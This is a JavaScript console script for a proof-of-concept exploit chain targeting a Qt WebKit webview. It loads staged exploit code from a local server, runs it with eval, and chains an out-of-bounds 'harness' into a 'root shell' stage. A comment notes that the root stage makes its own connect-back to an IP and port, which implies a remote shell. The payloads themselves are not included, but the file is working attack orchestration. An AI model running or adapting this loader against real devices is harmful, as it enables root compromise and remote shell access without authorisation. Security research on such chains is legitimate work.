// console.js - WebView console: loads the exploit chain, prints a live log.
// Plain console interface: no buttons, no panels.
// ES5 only: the webview is Qt WebKit / JSC.
(function () {
  'use strict';

  var cfg = PocConfig.merge(PocConfig.defaults, PocConfig.loadLocal());
  var logEl = null;
  var statusEl = null;
  var busy = false;

  // ------------------------------------------------------------- utilities --
  function hex(n) { return ('00000000' + (n >>> 0).toString(16)).slice(-8); }

  function xhr(method, url, body, ctype, cb) {
    var x = new XMLHttpRequest();
    try { x.open(method, url, true); } catch (e) { cb(0, ''); return; }
    if (ctype) { try { x.setRequestHeader('Content-Type', ctype); } catch (e) {} }
    x.onreadystatechange = function () {
      if (x.readyState === 4) cb(x.status, x.responseText || '');
    };
    try { x.send(body || null); } catch (e) { cb(0, ''); }
  }

  // Mirror logs to the PC (server.py keeps them for the next console load).
  function postLog(text) {
    try {
      xhr('POST', '/__result', JSON.stringify({ type: 'log', value: text }),
        'application/json', function () {});
    } catch (e) {}
  }

  function show(msg, cls) {
    var text = String(msg);
    if (!logEl) return;
    var line = document.createElement('div');
    line.className = 'line' + (cls ? ' ' + cls : '');
    if (cfg.timestamps) {
      var t = document.createElement('span');
      t.className = 't';
      t.textContent = new Date().toTimeString().slice(0, 8);
      line.appendChild(t);
    }
    line.appendChild(document.createTextNode(text));
    logEl.appendChild(line);
    while (logEl.children.length > cfg.logLimit) logEl.removeChild(logEl.firstChild);
    logEl.scrollTop = logEl.scrollHeight;
  }

  function log(msg, cls) {
    show(msg, cls);
    postLog(String(msg));
  }

  function setStatus(s) {
    if (statusEl) statusEl.textContent = s;
  }

  // ---------------------------------------------------------------- stages --

  // root.js resolves its connect-back IP/port itself from /__config, so it
  // needs no source patching here (and neither does any other runner).

  function runStage(label, url, patch, cb) {
    log('> ' + label, 'stage');
    setStatus('running: ' + label);
    if (cfg.verboseLogs) log('  loading ' + url, 'dim');
    xhr('GET', url, null, null, function (st, src) {
      if (st !== 200) {
        log('X ' + label + ': HTTP ' + st + ' loading ' + url, 'err');
        setStatus('failed: ' + label);
        cb(null);
        return;
      }
      if (patch) src = patch(src);
      var r;
      try {
        r = (0, eval)(src);
      } catch (e) {
        log('X ' + label + ' threw: ' + e, 'err');
        setStatus('threw: ' + label);
        cb(null);
        return;
      }
      var text = String(r);
      var bad = /(^|\s)(ERR|FAIL|THREW|NO_|NOSYM)/.test(text);
      log(text, bad ? 'err' : 'ok');
      setStatus(bad ? 'error in ' + label : label + ' done');
      cb(r);
    });
  }

  function runHarness(cb) {
    runStage('OOB harness', cfg.exploit.harness, null, cb);
  }

  function runRoot() {
    if (!window.__nc) {
      log('X root shell needs the OOB harness first (window.__nc missing)', 'err');
      return;
    }
    log('external terminal: ' +
      (cfg.listeners.externalTerm.enabled
        ? 'enabled on :' + cfg.listeners.externalTerm.port
        : 'disabled (config)'), 'dim');
    runStage('root shell', cfg.exploit.root, null, function () {});
  }

  function runAll() {
    if (busy) return;
    busy = true;
    runHarness(function (r) {
      busy = false;
      if (r && String(r).indexOf('NC RESULT') === 0) runRoot();
      else log('harness did not produce NC RESULT - not running root', 'dim');
    });
  }

  // ------------------------------------------------------------------ boot --
  function mount() {
    logEl = document.getElementById('log');
    statusEl = document.getElementById('status');
    if (statusEl) statusEl.textContent = 'idle';
  }

  function loadConfig(cb) {
    xhr('GET', '/__config', null, null, function (st, body) {
      if (st === 200) {
        try { cfg = PocConfig.merge(cfg, JSON.parse(body)); } catch (e) {}
      }
      cb();
    });
  }

  // Follow the bridge event stream: logs keep appearing after a relaunch.
  function watchEvents(since) {
    xhr('GET', '/__wait?since=' + since, null, null, function (st, body) {
      var next = since;
      if (st === 200) {
        try {
          var j = JSON.parse(body);
          (j.events || []).forEach(function (ev) {
            if (ev.type === 'log' || ev.type === 'result') {
              show(ev.type + ': ' + ev.value, 'dim');
            }
          });
          next = (typeof j.total === 'number') ? j.total : since;
        } catch (e) {}
      }
      setTimeout(function () { watchEvents(next); }, 1000);
    });
  }

  window.PocConsole = {
    log: log,
    runAll: runAll,
    runHarness: runHarness,
    runRoot: runRoot,
    config: function () { return cfg; }
  };

  // Capture uncaught exploit errors in the log.
  window.onerror = function (msg, src, line) {
    log('X onerror: ' + msg + ' (' + (src || '?') + ':' + (line || '?') + ')', 'err');
  };

  // Surface anything posted to the dev bridge (/__result).
  (function hookXhr() {
    var XO = XMLHttpRequest.prototype.open;
    var XS = XMLHttpRequest.prototype.send;
    XMLHttpRequest.prototype.open = function (m, u) {
      this.__pocUrl = String(u);
      return XO.apply(this, arguments);
    };
    XMLHttpRequest.prototype.send = function (b) {
      if (b && this.__pocUrl && this.__pocUrl.indexOf('/__result') >= 0) {
        try {
          var j = JSON.parse(b);
          if (j && j.type !== 'log' && j.value !== undefined) {
            show('[bridge] ' + j.value, 'dim');
          }
        } catch (e) {}
      }
      return XS.apply(this, arguments);
    };
  })();

  loadConfig(function () {
    mount();
    xhr('GET', '/__state', null, null, function (st, body) {
      var since = 0;
      if (st === 200) {
        try {
          var j = JSON.parse(body);
          (j.recentLogs || []).forEach(function (l) {
            var p = String(l).split('\t');
            show('history[' + p[0] + ']: ' + p.slice(1).join('\t'), 'dim');
          });
          since = j.events || 0;
        } catch (e) {}
      }
      watchEvents(since);
    });
    if (cfg.autoRun) setTimeout(runAll, 1500);
  });
})();
